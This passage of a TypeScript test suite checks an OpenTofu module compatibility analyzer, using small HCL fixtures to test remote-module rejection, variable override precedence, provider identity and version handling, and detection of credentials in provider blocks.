import { expect, test } from "bun:test";

import {
  analyzeOpenTofuCapsuleFiles,
  collectRootModuleOutputDeclarations,
  collectRootModuleVariableDeclarations,
} from "../../../../core/domains/sources/capsule_compatibility.ts";
import { InMemoryOpenTofuControlStore } from "../../../../core/domains/deploy-control/store.ts";
import type { SourceSnapshot } from "takosumi-contract/sources";

const snapshot: SourceSnapshot = {
  id: "snap_test",
  sourceId: "src_test",
  url: "https://github.com/acme/service.git",
  ref: "main",
  resolvedCommit: "abc123",
  path: ".",
  archiveRef:
    "workspaces/space_1/sources/src_test/snapshots/snap_test/source.tar.zst",
  archiveDigest: "sha256:archive",
  archiveSizeBytes: 123,
  fetchedByRunId: "ssr_test",
  fetchedAt: "2026-06-07T00:00:00.000Z",
};

test.each([
  "hashicorp/consul/aws",
  "git::https://example.com/modules/network.git?ref=0123456789abcdef",
])("fails closed for every remote module source, including pinned %s", (source) => {
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_remote_module",
    sourceSnapshot: snapshot,
    files: [
      {
        path: "main.tf",
        text: `
module "network" {
  source = "${source}"
}

output "ok" { value = true }
`,
      },
    ],
  });

  expect(result.level).toBe("unsupported");
  expect(result.providerPackages).toEqual([]);
  expect(result.rootProviderRequirements).toEqual([]);
  expect(result.findings).toContainEqual(
    expect.objectContaining({
      code: "remote_module_source_unsupported",
      compatibilityImpact: "unsupported",
    }),
  );
  expect(result.findings).not.toContainEqual(
    expect.objectContaining({ code: "remote_module_unpinned" }),
  );
});

test("child-only credential packages fail closed without becoming root binding prompts", () => {
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_child_provider_boundary",
    sourceSnapshot: snapshot,
    policy: {
      allowedProviders: ["*"],
      providerCredentials: {
        requiredProviders: ["cloudflare/cloudflare"],
      },
    },
    files: [
      {
        path: "main.tf",
        text: `
terraform {
  required_providers {
    aws = { source = "hashicorp/aws" }
  }
}
module "child" { source = "./modules/child" }
output "ok" { value = true }
`,
      },
      {
        path: "modules/child/providers.tf",
        text: `
terraform {
  required_providers {
    edge = {
      source = "cloudflare/cloudflare"
      configuration_aliases = [edge.zone]
    }
  }
}
`,
      },
    ],
  });

  expect(result.providerPackages).toEqual([
    {
      source: "registry.opentofu.org/cloudflare/cloudflare",
      allowed: true,
    },
    {
      source: "registry.opentofu.org/hashicorp/aws",
      allowed: true,
    },
  ]);
  expect(result.rootProviderRequirements).toEqual([
    {
      source: "registry.opentofu.org/hashicorp/aws",
      moduleLocalName: "aws",
    },
  ]);
  expect(result.level).toBe("unsupported");
  expect(result.findings).toContainEqual(
    expect.objectContaining({
      code: "binding_boundary_incomplete",
      compatibilityImpact: "unsupported",
    }),
  );
});

test("collectRootModuleVariableDeclarations preserves bounded type and default metadata", () => {
  expect(
    collectRootModuleVariableDeclarations([
      {
        path: "variables.tf",
        text: `
variable "service_name" {
  type = string
}

variable "replicas" {
  type    = number
  default = 1
}

variable "enabled" {
  type    = bool
  default = true
}

variable "settings" {
  type = object({
    region = string
  })
  default = {}
}

variable "untyped" {}
`,
      },
      {
        path: "modules/child/variables.tf",
        text: `
variable "ignored_child_variable" {
  type = string
}
`,
      },
    ]),
  ).toEqual([
    { name: "enabled", type: "boolean", hasDefault: true },
    { name: "replicas", type: "number", hasDefault: true },
    { name: "service_name", type: "string", hasDefault: false },
    { name: "settings", type: "json", hasDefault: true },
    { name: "untyped", type: "unknown", hasDefault: false },
  ]);
});

test.each([
  {
    label: "same root file",
    duplicatePath: "main.tf",
    files: [
      {
        path: "main.tf",
        text: `
variable "shared" {
  type    = string
  default = "first-value-must-not-become-a-finding"
}

variable "shared" {
  type    = number
  default = 2
}

variable "independent" {
  type = bool
}

output "ok" { value = true }
`,
      },
      {
        path: "modules/child/variables.tf",
        text: `
variable "shared" {
  type = bool
}
`,
      },
    ],
    declarations: [
      { name: "independent", type: "boolean", hasDefault: false },
    ],
  },
  {
    label: "different root files",
    duplicatePath: "variables.tofu",
    files: [
      {
        path: "main.tf",
        text: `
variable "shared" {
  type = string
}

output "ok" { value = true }
`,
      },
      {
        path: "variables.tofu",
        text: `
variable "shared" {
  type    = number
  default = 2
}

variable "independent" {
  type = bool
}
`,
      },
      {
        path: "modules/child/variables.tofu",
        text: `
variable "shared" {
  type = bool
}
`,
      },
    ],
    declarations: [
      { name: "independent", type: "boolean", hasDefault: false },
    ],
  },
])(
  "rejects duplicate selected-root variable declarations in $label without exposing values",
  ({ duplicatePath, files, declarations }) => {
    const result = analyzeOpenTofuCapsuleFiles({
      sourceId: "src_duplicate_root_variable",
      sourceSnapshot: snapshot,
      files,
    });

    expect(result.level).toBe("unsupported");
    expect(result.rootModuleVariableDeclarations).toEqual(declarations);
    const duplicateFindings = result.findings.filter(
      (finding) => finding.code === "duplicate_root_variable_declaration",
    );
    expect(duplicateFindings).toEqual([
      {
        severity: "error",
        compatibilityImpact: "unsupported",
        code: "duplicate_root_variable_declaration",
        message:
          "The selected root module declares the same variable more than once; the generic install contract cannot identify one declaration.",
        path: duplicatePath,
        context: { name: "shared" },
        suggestion:
          "Declare each selected-root variable exactly once; variables with the same name in child modules are independent.",
      },
    ]);
    expect(duplicateFindings[0]?.message).not.toContain("first-value");
    expect(duplicateFindings[0]?.message).not.toContain("2");
  },
);

test("duplicate analysis remains serializable through the strict stored report path", async () => {
  const analysis = analyzeOpenTofuCapsuleFiles({
    sourceId: snapshot.sourceId,
    sourceSnapshot: snapshot,
    files: [
      {
        path: "main.tf",
        text: `
variable "ambiguous" {
  type = string
}

variable "ambiguous" {
  type = number
}

variable "stable" {
  type = bool
}

output "ok" { value = true }
`,
      },
    ],
  });
  const store = new InMemoryOpenTofuControlStore();
  const persisted = await store.putCapsuleCompatibilityReport({
    id: "caprep_duplicate_root_variable",
    sourceId: snapshot.sourceId,
    sourceSnapshotId: snapshot.id,
    createdAt: "2026-06-07T00:00:00.000Z",
    ...analysis,
  });

  expect(persisted.level).toBe("unsupported");
  expect(persisted.rootModuleVariableDeclarations).toEqual([
    { name: "stable", type: "boolean", hasDefault: false },
  ]);
  expect(
    persisted.findings.filter(
      (finding) => finding.code === "duplicate_root_variable_declaration",
    ),
  ).toEqual([
    expect.objectContaining({
      path: "main.tf",
      context: { name: "ambiguous" },
    }),
  ]);
  await expect(
    store.getCapsuleCompatibilityReport(persisted.id),
  ).resolves.toEqual(persisted);
});

test("does not treat a same-name child-module variable as a root duplicate", () => {
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_child_same_name_variable",
    sourceSnapshot: snapshot,
    files: [
      {
        path: "main.tf",
        text: `
module "child" { source = "./modules/child" }

variable "shared" {
  type = string
}

output "ok" { value = true }
`,
      },
      {
        path: "modules/child/variables.tf",
        text: `
variable "shared" {
  type = number
}
`,
      },
    ],
  });

  expect(result.level).toBe("ready");
  expect(result.rootModuleVariableDeclarations).toEqual([
    { name: "shared", type: "string", hasDefault: false },
  ]);
  expect(result.findings).not.toContainEqual(
    expect.objectContaining({ code: "duplicate_root_variable_declaration" }),
  );
});

test("uses the same-basename .tofu file as the effective root configuration", () => {
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_effective_tofu_root_variable",
    sourceSnapshot: snapshot,
    files: [
      {
        path: "main.tf",
        text: `
variable "shared" {
  type = string
}

variable "shared" {
  type = number
}
`,
      },
      {
        path: "main.tofu",
        text: `
variable "selected" {
  type = bool
}

output "ok" { value = true }
`,
      },
    ],
  });

  expect(result.level).toBe("ready");
  expect(result.rootModuleVariableDeclarations).toEqual([
    { name: "selected", type: "boolean", hasDefault: false },
  ]);
  expect(result.findings).not.toContainEqual(
    expect.objectContaining({ code: "duplicate_root_variable_declaration" }),
  );
});

test.each([
  {
    label: "type-only override retains the base default",
    files: [
      {
        path: "main.tf",
        text: `
variable "service" {
  type    = string
  default = "base"
}

output "ok" { value = true }
`,
      },
      {
        path: "service_override.tf",
        text: `
variable "service" {
  type = number
}
`,
      },
    ],
    declarations: [{ name: "service", type: "number", hasDefault: true }],
  },
  {
    label: "default-only override retains the base type",
    files: [
      {
        path: "main.tf",
        text: `
variable "service" {
  type = string
}

output "ok" { value = true }
`,
      },
      {
        path: "service_override.tf",
        text: `
variable "service" {
  default = "override"
}
`,
      },
    ],
    declarations: [{ name: "service", type: "string", hasDefault: true }],
  },
])(
  "merges selected-root variable override metadata for $label",
  ({ files, declarations }) => {
    const result = analyzeOpenTofuCapsuleFiles({
      sourceId: "src_root_variable_override_metadata",
      sourceSnapshot: snapshot,
      files,
    });

    expect(result.level).toBe("ready");
    expect(result.rootModuleVariableDeclarations).toEqual(declarations);
    expect(result.findings).not.toContainEqual(
      expect.objectContaining({
        code: "duplicate_root_variable_declaration",
      }),
    );
    expect(result.findings).not.toContainEqual(
      expect.objectContaining({ code: "orphan_root_variable_override" }),
    );
  },
);

test("applies multiple same-name root overrides in filename order independent of input order", () => {
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_root_variable_override_order",
    sourceSnapshot: snapshot,
    files: [
      {
        path: "z_override.tf",
        text: `
variable "service" {
  type = bool
}
`,
      },
      {
        path: "main.tf",
        text: `
variable "service" {
  type = string
}

output "ok" { value = true }
`,
      },
      {
        path: "a_override.tf",
        text: `
variable "service" {
  type    = number
  default = 1
}
`,
      },
    ],
  });

  expect(result.level).toBe("ready");
  expect(result.rootModuleVariableDeclarations).toEqual([
    { name: "service", type: "boolean", hasDefault: true },
  ]);
});

test.each([
  ["z_override.tf", "ä_override.tf"],
  ["\uE000_override.tf", "\u{10000}_override.tf"],
])("orders override filenames by Unicode code-point order: %s then %s", (earlier, later) => {
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_root_variable_unicode_override_order",
    sourceSnapshot: snapshot,
    files: [
      { path: later, text: 'variable "service" { type = bool }' },
      {
        path: "main.tf",
        text: 'variable "service" { type = string }\noutput "ok" { value = true }',
      },
      { path: earlier, text: 'variable "service" { type = number }' },
    ],
  });

  expect(result.level).toBe("ready");
  expect(result.rootModuleVariableDeclarations).toEqual([
    { name: "service", type: "boolean", hasDefault: false },
  ]);
});

test("merges multiple same-name variable blocks within one root override file by position", () => {
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_root_variable_override_blocks",
    sourceSnapshot: snapshot,
    files: [
      {
        path: "main.tf",
        text: `
variable "service" {
  type = string
}

output "ok" { value = true }
`,
      },
      {
        path: "override.tf",
        text: `
variable "service" {
  type = number
}

variable "service" {
  default = 1
}
`,
      },
    ],
  });

  expect(result.level).toBe("ready");
  expect(result.rootModuleVariableDeclarations).toEqual([
    { name: "service", type: "number", hasDefault: true },
  ]);
});

test("base duplicate variables remain unsupported even when an override targets the same name", () => {
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_root_variable_override_duplicate_base",
    sourceSnapshot: snapshot,
    files: [
      {
        path: "main.tf",
        text: `
variable "ambiguous" { type = string }
variable "ambiguous" { type = number }
output "ok" { value = true }
`,
      },
      {
        path: "override.tf",
        text: `
variable "ambiguous" { type = bool }
`,
      },
    ],
  });

  expect(result.level).toBe("unsupported");
  expect(result.rootModuleVariableDeclarations).toEqual([]);
  expect(result.findings).toContainEqual(
    expect.objectContaining({
      code: "duplicate_root_variable_declaration",
      path: "main.tf",
      context: { name: "ambiguous" },
    }),
  );
  expect(result.findings).not.toContainEqual(
    expect.objectContaining({ code: "orphan_root_variable_override" }),
  );
});

test("same-basename .tofu override shadows the lower-precedence .tf override", () => {
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_root_variable_override_tofu",
    sourceSnapshot: snapshot,
    files: [
      {
        path: "main.tf",
        text: `
variable "service" {
  type = string
}

output "ok" { value = true }
`,
      },
      {
        path: "service_override.tf",
        text: `
variable "service" {
  type    = number
  default = 1
}
`,
      },
      {
        path: "service_override.tofu",
        text: `
variable "service" {
  type = bool
}
`,
      },
    ],
  });

  expect(result.level).toBe("ready");
  expect(result.rootModuleVariableDeclarations).toEqual([
    { name: "service", type: "boolean", hasDefault: false },
  ]);
});

test("orphan root variable overrides fail closed without inventing declaration metadata", () => {
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_root_variable_orphan_override",
    sourceSnapshot: snapshot,
    files: [
      {
        path: "main.tf",
        text: 'output "ok" { value = true }',
      },
      {
        path: "orphan_override.tf",
        text: `
variable "orphan" {
  type    = string
  default = "must-not-become-metadata"
}
`,
      },
    ],
  });

  expect(result.level).toBe("unsupported");
  expect(result.rootModuleVariableDeclarations).toEqual([]);
  expect(result.findings).toEqual([
    {
      severity: "error",
      compatibilityImpact: "unsupported",
      code: "orphan_root_variable_override",
      message:
        "The selected root override file changes a variable that has no base declaration; the generic install contract cannot infer a declaration.",
      path: "orphan_override.tf",
      context: { name: "orphan" },
      suggestion:
        "Declare the variable in a non-override selected-root file before overriding its metadata.",
    },
  ]);
  expect(JSON.stringify(result.findings)).not.toContain(
    "must-not-become-metadata",
  );
});

test("collectRootModuleOutputDeclarations preserves OpenTofu Output metadata", () => {
  expect(
    collectRootModuleOutputDeclarations([
      {
        path: "outputs.tf",
        text: `
output "launch_url" {
  value = local.launch_url
}

output "private_signing_material" {
  value     = local.signing_key
  sensitive = true
}

output "transient_session" {
  value     = local.session
  ephemeral = true
}
`,
      },
      {
        path: "modules/child/outputs.tf",
        text: `
output "ignored_child_output" {
  value     = "child"
  sensitive = true
}
`,
      },
    ]),
  ).toEqual([
    { name: "launch_url", sensitive: false, ephemeral: false },
    { name: "private_signing_material", sensitive: true, ephemeral: false },
    { name: "transient_session", sensitive: false, ephemeral: true },
  ]);
});

test("rejects an ephemeral root Output that cannot enter the persisted Capsule ledger", () => {
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_test",
    sourceSnapshot: snapshot,
    files: [
      {
        path: "outputs.tf",
        text: `
output "transient_session" {
  value     = "transient"
  ephemeral = true
}
`,
      },
    ],
  });

  expect(result.level).toBe("unsupported");
  expect(result.findings).toContainEqual(
    expect.objectContaining({
      code: "ephemeral_root_output_unsupported",
      compatibilityImpact: "unsupported",
    }),
  );
  expect(result.rootModuleOutputs).toEqual([
    { name: "transient_session", sensitive: false, ephemeral: true },
  ]);
});

test("fails closed when Output metadata is a constant expression the static gate cannot preserve", () => {
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_test",
    sourceSnapshot: snapshot,
    files: [
      {
        path: "outputs.tf",
        text: `
output "computed_metadata" {
  value     = "value"
  sensitive = 1 == 1
}
`,
      },
    ],
  });

  expect(result.level).toBe("unsupported");
  expect(result.findings).toContainEqual(
    expect.objectContaining({
      code: "output_metadata_expression_unsupported",
      compatibilityImpact: "unsupported",
    }),
  );
  expect(result.rootModuleOutputs).toEqual([
    { name: "computed_metadata", sensitive: null, ephemeral: false },
  ]);
});

test("analyzes a reusable OpenTofu module as ready", () => {
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_test",
    sourceSnapshot: snapshot,
    files: [
      {
        path: "main.tf",
        text: `
terraform {
  required_providers {
    aws = {
      source = "hashicorp/aws"
    }
  }
}

variable "bucket_name" {
  type = string
}

resource "aws_s3_bucket" "attachments" {
  bucket = var.bucket_name
}

output "attachments_bucket" {
  value = aws_s3_bucket.attachments.bucket
}
`,
      },
    ],
  });

  expect(result.level).toBe("ready");
  expect(result.providerPackages).toEqual([
    {
      source: "registry.opentofu.org/hashicorp/aws",
      allowed: true,
    },
  ]);
  expect(result.rootProviderRequirements).toEqual([
    {
      source: "registry.opentofu.org/hashicorp/aws",
      moduleLocalName: "aws",
    },
  ]);
  expect(result.resources).toEqual([
    { type: "aws_s3_bucket", count: 1, allowed: true },
  ]);
  expect(result.findings.map((finding) => finding.code)).toEqual([
    "dependency_lock_missing",
  ]);
});

test("preserves literal version constraints for a canonical Terraform Registry provider", () => {
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_provider_version",
    sourceSnapshot: snapshot,
    policy: {
      allowedProviders: ["registry.terraform.io/tako0614/takoform"],
      providerCredentials: {
        requiredProviders: ["registry.terraform.io/tako0614/takoform"],
      },
    },
    files: [
      {
        path: "main.tf",
        text: `
terraform {
  required_providers {
    takoform = {
      source  = "registry.terraform.io/tako0614/takoform"
      version = "= 2.1.1"
    }
  }
}

output "ok" {
  value = true
}
`,
      },
    ],
  });

  expect(result.level).toBe("ready");
  expect(result.providerPackages).toEqual([
    {
      source: "registry.terraform.io/tako0614/takoform",
      version: "2.1.1",
      allowed: true,
    },
  ]);
  expect(result.rootProviderRequirements).toEqual([
    {
      source: "registry.terraform.io/tako0614/takoform",
      moduleLocalName: "takoform",
      version: "2.1.1",
      credentialRequired: true,
    },
  ]);
  expect(result.findings.map((finding) => finding.code)).toEqual([
    "dependency_lock_missing",
  ]);
});

test("does not alias a Terraform Registry provider to the OpenTofu default registry", () => {
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_provider_registry_mismatch",
    sourceSnapshot: snapshot,
    policy: {
      allowedProviders: ["tako0614/takoform"],
    },
    files: [
      {
        path: "main.tf",
        text: `
terraform {
  required_providers {
    takoform = {
      source = "registry.terraform.io/tako0614/takoform"
    }
  }
}
`,
      },
    ],
  });

  expect(result.level).toBe("unsupported");
  expect(result.providerPackages).toEqual([
    {
      source: "registry.terraform.io/tako0614/takoform",
      allowed: false,
    },
  ]);
  expect(result.findings.map(({ code }) => code)).toContain(
    "provider_not_allowed",
  );
});

test("fails closed on a non-literal required provider version", () => {
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_provider_dynamic_version",
    sourceSnapshot: snapshot,
    files: [
      {
        path: "main.tf",
        text: `
variable "provider_version" {
  type = string
}

terraform {
  required_providers {
    cloudflare = {
      source  = "cloudflare/cloudflare"
      version = var.provider_version
    }
  }
}

output "ok" {
  value = true
}
`,
      },
    ],
  });

  expect(result.level).toBe("unsupported");
  expect(result.providerPackages).toEqual([]);
  expect(result.rootProviderRequirements).toEqual([]);
  expect(result.findings.map((finding) => finding.code)).toContain(
    "opentofu_configuration_provider_declaration_incomplete",
  );
});

test("omits a provider version when the provider appears across reachable modules", () => {
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_provider_intersecting_versions",
    sourceSnapshot: snapshot,
    files: [
      {
        path: "main.tf",
        text: `
terraform {
  required_providers {
    cloudflare = {
      source  = "cloudflare/cloudflare"
      version = ">= 5.0"
    }
  }
}

module "service" {
  source = "./modules/service"
}

output "ok" {
  value = true
}
`,
      },
      {
        path: "modules/service/main.tf",
        text: `
terraform {
  required_providers {
    cloudflare = {
      source  = "cloudflare/cloudflare"
      version = "< 6.0"
      configuration_aliases = [cloudflare.zone]
    }
  }
}
`,
      },
    ],
  });

  expect(result.level).toBe("ready");
  expect(result.providerPackages).toEqual([
    {
      source: "registry.opentofu.org/cloudflare/cloudflare",
      allowed: true,
    },
  ]);
  expect(result.rootProviderRequirements).toEqual([
    {
      source: "registry.opentofu.org/cloudflare/cloudflare",
      moduleLocalName: "cloudflare",
    },
  ]);
  expect(result.findings.map((finding) => finding.code)).toEqual([
    "dependency_lock_missing",
  ]);
});

test("omits provider versions when local names share one canonical source", () => {
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_provider_canonical_source_duplicates",
    sourceSnapshot: snapshot,
    files: [
      {
        path: "main.tf",
        text: `
terraform {
  required_providers {
    aws = {
      source  = "hashicorp/aws"
      version = ">= 5.0"
    }
    cloud = {
      source  = "registry.opentofu.org/hashicorp/aws"
      version = "< 6.0"
    }
  }
}

output "ok" {
  value = true
}
`,
      },
    ],
  });

  expect(result.level).toBe("ready");
  expect(result.providerPackages).toEqual([
    {
      source: "registry.opentofu.org/hashicorp/aws",
      allowed: true,
    },
  ]);
  expect(result.rootProviderRequirements).toEqual([
    {
      source: "registry.opentofu.org/hashicorp/aws",
      moduleLocalName: "aws",
    },
    {
      source: "registry.opentofu.org/hashicorp/aws",
      moduleLocalName: "cloud",
    },
  ]);
  expect(result.findings.map((finding) => finding.code)).toEqual([
    "dependency_lock_missing",
  ]);
});

test("fails closed on a quoted template provider version", () => {
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_provider_quoted_template_version",
    sourceSnapshot: snapshot,
    files: [
      {
        path: "main.tf",
        text: `
variable "provider_version" {
  type = string
}

terraform {
  required_providers {
    cloudflare = {
      source  = "cloudflare/cloudflare"
      version = "\${var.provider_version}"
    }
  }
}

output "ok" {
  value = true
}
`,
      },
    ],
  });

  expect(result.level).toBe("unsupported");
  expect(result.providerPackages).toEqual([]);
  expect(result.rootProviderRequirements).toEqual([]);
  expect(result.findings.map((finding) => finding.code)).toContain(
    "opentofu_configuration_provider_declaration_incomplete",
  );
});

test("treats provider-free output modules as runnable", () => {
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_test",
    sourceSnapshot: snapshot,
    files: [
      {
        path: "main.tf",
        text: `
variable "base_domain" {
  type = string
}

locals {
  public_origin = "https://\${var.base_domain}"
}

output "public_origin" {
  value = local.public_origin
}
`,
      },
    ],
  });

  expect(result.level).toBe("ready");
  expect(result.providerPackages).toEqual([]);
  expect(result.rootProviderRequirements).toEqual([]);
  expect(result.resources).toEqual([]);
  expect(result.dataSources).toEqual([]);
  expect(result.provisioners).toEqual([]);
  expect(result.findings).toEqual([]);
});

test("preserves provider and backend blocks instead of auto-rewriting HCL", () => {
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_test",
    sourceSnapshot: snapshot,
    files: [
      {
        path: "main.tf",
        text: `
terraform {
  backend "s3" {}
  required_providers {
    cloudflare = {
      source = "cloudflare/cloudflare"
      configuration_aliases = [
        cloudflare.main,
        cloudflare.zone
      ]
    }
  }
}

provider "cloudflare" {
  alias = "zone"
}

output "public_url" {
  value = "https://example.com"
}
`,
      },
    ],
  });

  expect(result.level).toBe("ready");
  expect(result.providerPackages).toEqual([
    {
      source: "registry.opentofu.org/cloudflare/cloudflare",
      allowed: true,
    },
  ]);
  expect(result.rootProviderRequirements).toEqual([
    {
      source: "registry.opentofu.org/cloudflare/cloudflare",
      moduleLocalName: "cloudflare",
    },
    {
      source: "registry.opentofu.org/cloudflare/cloudflare",
      moduleLocalName: "cloudflare",
      childAlias: "main",
    },
    {
      source: "registry.opentofu.org/cloudflare/cloudflare",
      moduleLocalName: "cloudflare",
      childAlias: "zone",
    },
  ]);
  expect(result.findings.map((finding) => finding.code)).toContain(
    "backend_state_isolated",
  );
  expect(result.findings.map((finding) => finding.code)).toContain(
    "provider_configuration_preserved",
  );
  expect(result).not.toHaveProperty("normalizedObjectKey");
  expect(result).not.toHaveProperty("normalizedDigest");
  expect(result).not.toHaveProperty("normalizedFiles");
});

test("keeps the immutable source archive when backend isolation is needed", () => {
  const migrationSql = "CREATE TABLE accounts (id TEXT PRIMARY KEY);\n";
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_test",
    sourceSnapshot: snapshot,
    files: [
      {
        path: "main.tf",
        text: `
terraform {
  backend "s3" {}
  required_providers {
    cloudflare = {
      source = "cloudflare/cloudflare"
    }
  }
}

output "public_url" {
  value = "https://example.com"
}
`,
      },
      {
        path: "migrations/001_init.sql",
        text: migrationSql,
      },
    ],
  });

  expect(result.level).toBe("ready");
  expect(result).not.toHaveProperty("normalizedFiles");
  expect(result).not.toHaveProperty("normalizedObjectKey");
  expect(result).not.toHaveProperty("normalizedDigest");
});

test("keeps the original archive for ready capsules with non-.tf files", () => {
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_test",
    sourceSnapshot: snapshot,
    files: [
      {
        path: "main.tf",
        text: `
terraform {
  required_providers {
    aws = {
      source = "hashicorp/aws"
    }
  }
}

resource "aws_s3_bucket" "attachments" {
  bucket = "attachments"
}

output "attachments_bucket" {
  value = aws_s3_bucket.attachments.bucket
}
`,
      },
      {
        path: "migrations/001_init.sql",
        text: "CREATE TABLE accounts (id TEXT PRIMARY KEY);\n",
      },
    ],
  });

  expect(result.level).toBe("ready");
  expect(result).not.toHaveProperty("normalizedFiles");
  expect(result).not.toHaveProperty("normalizedObjectKey");
  expect(result).not.toHaveProperty("normalizedDigest");
});

test("requires patch when provider credentials are in source", () => {
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_test",
    sourceSnapshot: snapshot,
    files: [
      {
        path: "main.tf",
        text: `
terraform {
  required_providers {
    aws = {
      source = "hashicorp/aws"
    }
  }
}

provider "aws" {
  access_key = var.aws_access_key
}

output "public_url" {
  value = "https://example.com"
}
`,
      },
    ],
  });

  expect(result.level).toBe("needs_patch");
  expect(result.findings.map((finding) => finding.code)).toContain(
    "provider_credentials_in_source",
  );
  expect(
    result.findings.find(
      (finding) => finding.code === "provider_credentials_in_source",
    )?.context,
  ).toEqual({ provider: "aws" });
});

test("uses explicit policy allowlists when classifying gate findings", () => {
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_test",
    sourceSnapshot: snapshot,
    policy: {
      allowedProviders: [
        "registry.opentofu.org/custom/provider",
        "registry.opentofu.org/hashicorp/external",
        "registry.opentofu.org/hashicorp/null",
      ],
      allowedResourceTypes: ["custom_resource", "null_resource"],
      allowedDataSourceTypes: ["external"],
      allowedProvisionerTypes: ["local-exec"],
    },
    files: [
      {
        path: "main.tf",
        text: `
terraform {
  required_providers {
    custom = {
      source = "custom/provider"
    }
  }
}

resource "custom_resource" "ok" {}

data "external" "ok" {
  program = ["echo", "{}"]
}

resource "null_resource" "setup" {
  provisioner "local-exec" {
    command = "true"
  }
}

output "public_url" {
  value = "https://example.com"
}
`,
      },
    ],
  });

  expect(result.level).toBe("ready");
  expect(result.providerPackages).toEqual([
    {
      source: "registry.opentofu.org/custom/provider",
      allowed: true,
    },
    {
      source: "registry.opentofu.org/hashicorp/external",
      allowed: true,
    },
    {
      source: "registry.opentofu.org/hashicorp/null",
      allowed: true,
    },
  ]);
  expect(result.rootProviderRequirements).toEqual([
    {
      source: "registry.opentofu.org/custom/provider",
      moduleLocalName: "custom",
    },
    {
      source: "registry.opentofu.org/hashicorp/external",
      moduleLocalName: "external",
    },
    {
      source: "registry.opentofu.org/hashicorp/null",
      moduleLocalName: "null",
    },
  ]);
  expect(result.resources).toEqual([
    { type: "custom_resource", count: 1, allowed: true },
    { type: "null_resource", count: 1, allowed: true },
  ]);
  expect(result.dataSources).toEqual([{ type: "external", allowed: true }]);
  expect(result.provisioners).toEqual([{ type: "local-exec", allowed: true }]);
  expect(result.findings.map((finding) => finding.code)).toEqual([
    "dependency_lock_missing",
  ]);
});

test("preserves module-local provider identity and marks arbitrary credential requirements explicitly", () => {
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_provider_identity",
    sourceSnapshot: snapshot,
    policy: {
      allowedProviders: ["*"],
      providerCredentials: {
        requiredProviders: ["registry.opentofu.org/acme/service"],
      },
    },
    files: [
      {
        path: "main.tf",
        text: `
terraform {
  required_providers {
    primary = {
      source = "acme/service"
      configuration_aliases = [primary.archive]
    }
    secondary = {
      source = "other/service"
    }
  }
}

output "ok" {
  value = true
}
`,
      },
    ],
  });

  expect(result.level).toBe("ready");
  expect(result.providerPackages).toEqual([
    {
      source: "registry.opentofu.org/acme/service",
      allowed: true,
    },
    {
      source: "registry.opentofu.org/other/service",
      allowed: true,
    },
  ]);
  expect(result.rootProviderRequirements).toEqual([
    {
      source: "registry.opentofu.org/acme/service",
      moduleLocalName: "primary",
      credentialRequired: true,
    },
    {
      source: "registry.opentofu.org/acme/service",
      moduleLocalName: "primary",
      childAlias: "archive",
      credentialRequired: true,
    },
    {
      source: "registry.opentofu.org/other/service",
      moduleLocalName: "secondary",
    },
  ]);
});

test("derives canonical provider identities from .tofu and keeps default plus every child alias", () => {
  const result = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_tofu_provider_identities",
    sourceSnapshot: snapshot,
    policy: {
      allowedProviders: ["cloudflare/cloudflare"],
      providerCredentials: { requiredProviders: ["cloudflare/cloudflare"] },
    },
    files: [
      {
        path: "main.tofu",
        text: `
terraform {
  required_providers {
    edge = {
      source = "cloudflare/cloudflare"
      version = "~> 5.0"
      configuration_aliases = [edge.zone, edge.account]
    }
  }
}

output "ok" {
  value = true
}
`,
      },
    ],
  });

  expect(result.level).toBe("ready");
  expect(
    result.rootProviderRequirements.map((requirement) => ({
      source: requirement.source,
      moduleLocalName: requirement.moduleLocalName,
      childAlias: requirement.childAlias,
      version: requirement.version,
      credentialRequired: requirement.credentialRequired,
    })),
  ).toEqual([
    {
      source: "registry.opentofu.org/cloudflare/cloudflare",
      moduleLocalName: "edge",
      childAlias: undefined,
      version: undefined,
      credentialRequired: true,
    },
    {
      source: "registry.opentofu.org/cloudflare/cloudflare",
      moduleLocalName: "edge",
      childAlias: "account",
      version: undefined,
      credentialRequired: true,
    },
    {
      source: "registry.opentofu.org/cloudflare/cloudflare",
      moduleLocalName: "edge",
      childAlias: "zone",
      version: undefined,
      credentialRequired: true,
    },
  ]);
});

test("JSON provider declarations contribute identities and malformed JSON fails closed", () => {
  const valid = analyzeOpenTofuCapsuleFiles({
    sourceId: "src_json_provider",
    sourceSnapshot: snapshot,
    files: [
      {
        path: "main.tf",
        text: 'output "ok" { value = true }\n',
      },
      {
        path: "providers.tf.json",
        text: JSON.stringify({
          terraform: {
            required_providers: {
              random: {
                source: "hashicorp/random",
                version: "= 3.7.2",
              },
            },
          },
        }),
      },
    ],
  });
  expect(valid.providerPackages).toContainEqual(
    expect.objectContaining({
      source: "registry.opentofu.org/hashicorp/random",
      version: "3.7.2",
      allowed: true,
    }),
  );
  expect(valid.rootProviderRequirements).toContainEqual(
    expect.objectContaining({
      source: "registry.opentofu.org/hashicorp/random",
      moduleLocalName: "random",
      version: "3.7.2",
    }),
  );
  expect(valid.findings.map((finding) => finding.code)).toContain(
